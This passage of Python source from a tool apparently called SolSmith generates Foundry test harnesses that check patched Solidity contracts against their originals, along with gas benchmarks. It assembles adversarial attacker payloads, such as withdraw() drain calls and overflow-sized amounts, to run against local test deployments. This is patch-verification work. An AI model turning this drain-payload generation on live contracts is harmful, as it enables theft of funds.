        return src.replace(raw, mapped)

    fund_ep, drain_ep = discover_actors(eps, drain_hint)
    actor_kw = dict(
        fund_call=attacker_payload(fund_ep, "deposit()"),
        drain_call=attacker_payload(drain_ep, "withdraw()"),
        # Two receivers, or `cnt * _value` has nothing to wrap with.
        drain_large=attacker_payload(drain_ep, "withdraw()", "(uint256(1) << 128)"
                                     ).replace("_addrs()", "_pair()"),
        drain_huge=attacker_payload(drain_ep, "withdraw()", "(uint256(1) << 255)"
                                    ).replace("_addrs()", "_pair()"),
        # Every word the actor chooses is the marker, so whichever one lands is seen. And
        # a small amount, for `require(number <= 10)`, with the address as its evidence.
        drain_marked=attacker_payload(drain_ep, "withdraw()", "MARK"
                                      ).replace("bytes32(0)", "bytes32(MARK)"),
        drain_small=attacker_payload(drain_ep, "withdraw()", "1"),
        guess_sig=(g.sig if (g := discover_guess(eps)) else "guess(uint256)"),
        lock_sig=(k.sig if (k := discover_lock(eps)) else "lockInGuess(bytes32)"),
        acc_sig=(a.sig if (a := discover_accumulator(eps)) else ""),
        probe_payloads=render_probe_payloads(eps),
        drain_value="1 ether" if drain_ep is not None and drain_ep.is_payable else "0",
        literal_callees=tuple(external_addresses(original_source)),
    )
    actors = (select_attackers(findings, pattern_ids, **actor_kw)
              if mode is EquivalenceMode.CONDITIONAL else [])

    source = generate(
        name=f"SolSmith{contract}Diff", mode=mode, orig=contract, patched=contract,
        actor_names=[n for n, _ in actors],
        orig_path=f"./orig/{contract}.sol", patched_path=f"./patched/{contract}.sol",
        functions=eps, findings=findings, pragma=pragma, ctor_args=ctor_args,
        n_slots=n_slots, etch_source=original_source,
        ctor_value=constructor_value(slither_contract),
        ctor_encoded=ctor_encoded_args(slither_contract),
        ctor_value_opt=constructor_value_option(slither_contract),
        slither_contract=slither_contract,
        fallback_target=drain_hint, pattern_ids=pattern_ids, chunk=chunk,
    )
    if needs_bytecode_deployment(original_source):
        from ..kg.corpus import solc_for_pragma

        solc_bin = solc_for_pragma(original_source)
        if solc_bin is None:
            raise RuntimeError(
                "no installed compiler matches this contract's pragma; "
                "run `solc-select install <version>`")
        template = (_BYTECODE_STRICT if mode is EquivalenceMode.STRICT
                    else _BYTECODE_CONDITIONAL)
        policy = ComparisonPolicy.for_plan(pattern_ids or [])
        body = dict(
            pragma="^0.8.20", name=f"SolSmith{contract}Diff",
            ctor_value=constructor_value(slither_contract),
            ctor_encoded=ctor_encoded_args(slither_contract),
            origin_prank=origin_prank(slither_contract),
            lib_etches=library_etches(original_source, contract, solc_bin),
            orig_code=creation_bytecode(original_source, contract, solc_bin),
            patched_code=creation_bytecode(patched_source, contract, solc_bin),
            # The plan's comparison policy, as the typed path has always passed. Omitted
            # here, so the legacy path -- most of a vulnerability corpus -- compared
            # revert data under `gas.custom_errors` and returndata under
            # `gas.bitmap_role_packing`, which the policy exists to switch off.
            diff_tests=render_diff_tests(eps, mode, policy),
            # Filled only in the check contract rendered below.
            check_tests="",
            seed_calls=(render_etch_calls(original_source)
                        + ("" if mode is EquivalenceMode.STRICT else
                           render_balance_seeds(slither_contract, len(actors),
                                                eps=eps, bytecode=True))
                        + render_seed_calls(eps)),
            deploy_helper=_DEPLOY_HELPER,
            storage_helper=(_RECEIVE_HELPER + _LOG_HELPER
                            + _STORAGE_HELPER.format(n_slots=n_slots)),
        )
        if mode is not EquivalenceMode.STRICT:
            body["storage_helper"] += (_SLOTS_HELPER.format(n_hint_slots=n_slots)
                                       + _ATTEMPT_HELPER.format(
                                     warp_window=warp_window_for(findings)))
            # Same grouping and normalisation as `generate`. This branch kept its own
            # copy reading `f["detector"]` directly, so on the legacy path -- which is
            # most of a vulnerability corpus -- every adversarial test was still named
            # `case{i}` and documented as "? on ?", and duplicates were still emitted.
            names = [n for n, _ in actors] or ["Attacker0"]
            body["actor_fields"] = render_actor_fields(len(names))
            body["actor_init"] = render_actor_init(len(names))
            body["adv_tests"] = "\n".join(
                _ADV_TEST.format(fn=g["fn"], target=g["target"], n_hint_slots=n_slots,
                                 actor=name, idx=i,
                                 suffix=f"_{i}" if len(names) > 1 else "",
                                 detector=", ".join(d for d in g["detectors"] if d) or "?")
                for g in group_adversarial_cases(
                    findings, drain_hint, pattern_ids).values()
                for i, name in enumerate(names))
            source = laid_out(chunked(template, body, eps, mode, policy, chunk))
            return write_harness(
                out_dir, f"SolSmith{contract}Diff", source, include_attacker=True,
                attacker_source=join_actors([src for _, src in actors]))
        # The symbolic twins, which this branch never rendered: `_BYTECODE_STRICT` had no
        # slot for them, so halmos found no `check_*` function on 142 of the 143 corpus
        # files and tier 3 was inconclusive on every round that reached it. The typed
        # path has carried them all along.
        twins = check_contract(
            template, _BYTECODE_HEADER.format(pragma=body["pragma"]), body,
            render_check_tests(eps, policy))
        return write_harness(out_dir, f"SolSmith{contract}Diff",
                             laid_out(chunked(template, body, eps, mode, policy, chunk))
                             + twins)

    return write_harness(
        out_dir, f"SolSmith{contract}Diff", laid_out(source),
        include_attacker=mode is EquivalenceMode.CONDITIONAL,
        attacker_source=join_actors([src for _, src in actors]),
    )


# --------------------------------------------------------------------------------------
# Gas probe
# --------------------------------------------------------------------------------------

_GAS_PROBE = """// SPDX-License-Identifier: UNLICENSED
pragma solidity {pragma};

import "forge-std/Test.sol";
import {{{contract}}} from "../../src/{contract}.sol";

/// Auto-generated by SolSmith. Synthetic gas benchmark.
///
/// `forge snapshot` reports gas per *test*, so a contract that arrives without a test
/// suite has no runtime gas column at all -- every measurement comes back
/// `affected=0/0` and every optimization is rejected for "no gas improvement" no matter
/// how much it saved. This exercises each entrypoint once so there is something to
/// measure.
///
/// The probe is written before the baseline measurement and never regenerated, so the
/// before/after comparison holds the benchmark fixed and varies only the contract.
contract SolSmith{contract}Gas is Test {{
    {contract} internal c;
    address internal constant USER = address(0xB0B);

    function setUp() public {{
        {origin_prank}c = new {contract}({ctor_args});
        vm.deal(USER, 100 ether);
{seed}    }}

{probes}}}
"""

_GAS_PROBE_BYTECODE = """// SPDX-License-Identifier: UNLICENSED
pragma solidity {pragma};

import "forge-std/Test.sol";

/// Auto-generated by SolSmith. Synthetic gas benchmark, version-agnostic deployment.
///
/// The typed variant imports the contract, which pins the harness to a compiler line
/// compatible with it -- and forge-std floors at 0.8.13, so for a 0.4.x contract there
/// is no such line. `forge build` then failed with "Found incompatible versions", which
/// the loop reported as *"patched contract does not compile"*: a harness limitation
/// wearing the patch's name, on every contract in a corpus that is 142/143 legacy.
///
/// Deploying from creation bytecode removes the coupling entirely. Nothing here needs
/// the contract's type -- every probe already calls through
/// `address(c).call(abi.encodeWithSignature(...))`.
contract SolSmith{contract}Gas is Test {{
    address internal c;
    address internal constant USER = address(0xB0B);

    bytes internal constant CODE = hex"{code}";

    function setUp() public {{
        // Start on a plausible date, not at timestamp 1.
        //
        // Foundry begins at `block.timestamp == 1`, and a cooldown written as
        // `now >= lastWithdraw[msg.sender] + 1 weeks` compares against a zero-valued
        // mapping entry -- so the guard needs `now >= 604800` and fails for the whole
        // run. `etherstore` is exactly that shape. Contracts that gate on an elapsed
        // interval since "never" are common, and at timestamp 1 none of them are
        // reachable. The warp loop saves and restores `block.timestamp`, so a large
        // base is harmless to it.
        vm.warp(1700000000);            // 2023-11-14, comfortably past any epoch offset
        vm.deal(address(this), 1000 ether);
        {lib_etches}{origin_prank}c = _deploy(CODE, {ctor_value});
        vm.deal(USER, 100 ether);
{seed}    }}

{probes}
{deploy_helper}}}
"""

_GAS_PROBE_FN = """    function testGas_{fn}({decl}) public {{
        vm.prank(USER);
        (bool ok, ) = address(c).call{{value: {value}}}(
            abi.encodeWithSignature("{sig}"{args}));
        ok;   // a reverting entrypoint still costs gas, and that cost is comparable
    }}
"""


_SERVE_PROBE_FN = """    function testServe_{name}() public {{
        vm.prank(USER);
        (bool ok, ) = address(c).call{{value: {value}}}(
            abi.encodeWithSignature("{sig}"{args}));
        emit log_named_uint("served", ok ? 1 : 0);
    }}
"""


def render_serve_probes(eps: list[Entrypoint]) -> str:
    """One ordinary call per entrypoint, logging whether the contract served it.

    The gas probes keep a reverted call's gas -- they must, or every owner-only function
    would fail the baseline -- so a patch that makes a function *refuse* the caller reads
    as cheaper. The demo's lock-out patch to `Vault.withdraw()` showed a saving of about
    5,500 gas that was nothing but the refusal. These calls say, per function, whether an
    ordinary user is served at all, so `measure_delta` can leave a function the patch
    now refuses out of the saving. The arguments are the lock-out probe's: small, valid,
    and the caller's own address.
    """
    seen: dict[str, int] = {}
    out = []
    for e in eps:
        n = seen.get(e.name, 0)
        seen[e.name] = n + 1
        args = "".join(f", {_ordinary_arg(ty)}" for ty, _ in e.params).replace("BENIGN", "USER")
        out.append(_SERVE_PROBE_FN.format(
            name=e.name if n == 0 else f"{e.name}_{n}", sig=e.sig, args=args,
            value="1 ether" if e.is_payable else "0"))
    return "\n".join(out)


def gas_probe(contract: str, eps: list[Entrypoint], ctor_args: str = "",
              pragma: str = "^0.8.20", prank: str = "") -> str:
    """Render a synthetic per-entrypoint gas benchmark."""
    seed = "".join(
        f'        vm.prank(USER);\n'
        f'        (bool s{e.name}, ) = address(c).call{{value: 20 ether}}(\n'
        f'            abi.encodeWithSignature("{e.sig}"));\n'
        f'        s{e.name};\n'
        for e in eps if e.is_payable and not e.params
    )
    probes = "\n".join(
        _GAS_PROBE_FN.format(fn=e.name, decl=e.decl, sig=e.sig, args=e.call_args,
                             value="1 ether" if e.is_payable else "0")
        for e in eps
    )
    return _GAS_PROBE.format(contract=contract, ctor_args=ctor_args, pragma=pragma,
                             seed=seed, probes=probes + "\n" + render_serve_probes(eps),
                             origin_prank=prank)


def gas_probe_bytecode(contract: str, eps: list[Entrypoint], code: str,
                       ctor_value: str = "0", pragma: str = "^0.8.20",
                       prank: str = "", lib_etches: str = "") -> str:
    """The gas benchmark for a contract too old to import."""
    seed = "".join(
        f'        vm.prank(USER);\n'
        f'        (bool s{e.name}, ) = address(c).call{{value: 20 ether}}(\n'
        f'            abi.encodeWithSignature("{e.sig}"));\n'
        f'        s{e.name};\n'
        for e in eps if e.is_payable and not e.params
    )
    probes = "\n".join(
        _GAS_PROBE_FN.format(fn=e.name, decl=e.decl, sig=e.sig, args=e.call_args,
                             value="1 ether" if e.is_payable else "0")
        for e in eps
    )
    return _GAS_PROBE_BYTECODE.format(
        contract=contract, pragma=pragma, code=code.removeprefix("0x"),
        ctor_value=ctor_value, seed=seed, probes=probes + "\n" + render_serve_probes(eps),
        deploy_helper=_DEPLOY_HELPER, origin_prank=prank, lib_etches=lib_etches)


_PROBE_CODE = re.compile(r'bytes internal constant CODE = hex"([0-9a-fA-F]*)";')


def refresh_gas_probe(root: Path, contract: str, source_path: Path) -> bool:
    """Point a bytecode-deployed gas probe at the contract as it is *now*.

    The probe embeds the contract's creation bytecode, compiled when the probe was
    written -- before any patch. It was never refreshed, so on every contract too old for
    forge-std to import (most of SmartBugs) the probe kept deploying the original after
    a patch: runtime gas could not change, every verified repair reported +0, and a
    gas-only round could never pass its "gas improved" check. The calls the probe makes
    stay fixed, which is what holding the benchmark fixed means; the contract it
    deploys must follow the source. Linked libraries keep their etched code -- a patch
    to a library is out of scope here. Returns whether the probe was rewritten; a
    source that does not compile is left for the build to report.
    """
    probe = root / "test" / "solsmith_gas" / f"SolSmith{contract}Gas.t.sol"
    if not probe.exists():
        return False
    text = probe.read_text()
    m = _PROBE_CODE.search(text)
    if not m:
        return False                    # a typed probe imports the source: always current
    from ..kg.corpus import solc_for_pragma

    source = source_path.read_text()
    solc_bin = solc_for_pragma(source)
    if solc_bin is None:
        return False
    try:
        code = creation_bytecode(source, contract, solc_bin).removeprefix("0x")
    except Exception:                                             # noqa: BLE001
        return False
    if code == m.group(1):
        return False
    probe.write_text(text[:m.start(1)] + code + text[m.end(1):])
    return True


def write_gas_probe(out_dir: Path, contract: str, eps: list[Entrypoint],
                    ctor_args: str = "", source: str = "",
                    slither_contract=None) -> Path:
    """Write the benchmark, choosing the deployment strategy from the contract's pragma.

    `source` is optional so existing callers keep working; without it the typed probe is
    written, which is correct for anything forge-std can import.
    """
    out_dir.mkdir(parents=True, exist_ok=True)
    path = out_dir / f"SolSmith{contract}Gas.t.sol"
    if source and needs_bytecode_deployment(source):
        from ..kg.corpus import solc_for_pragma

        solc_bin = solc_for_pragma(source)
        if solc_bin is None:
            raise RuntimeError(
                f"{contract}: pragma predates forge-std's 0.8.13 floor and no matching "
                "solc is installed to compile it to bytecode -- try `solc-select install`"
            )
        code = creation_bytecode(source, contract, solc_bin)
        ctor_value = constructor_value(slither_contract)
        path.write_text(gas_probe_bytecode(
            contract, eps, code, ctor_value, prank=origin_prank(slither_contract),
            lib_etches=library_etches(source, contract, solc_bin)))
    else:
        path.write_text(gas_probe(contract, eps, ctor_args,
                                  prank=origin_prank(slither_contract)))
    return path
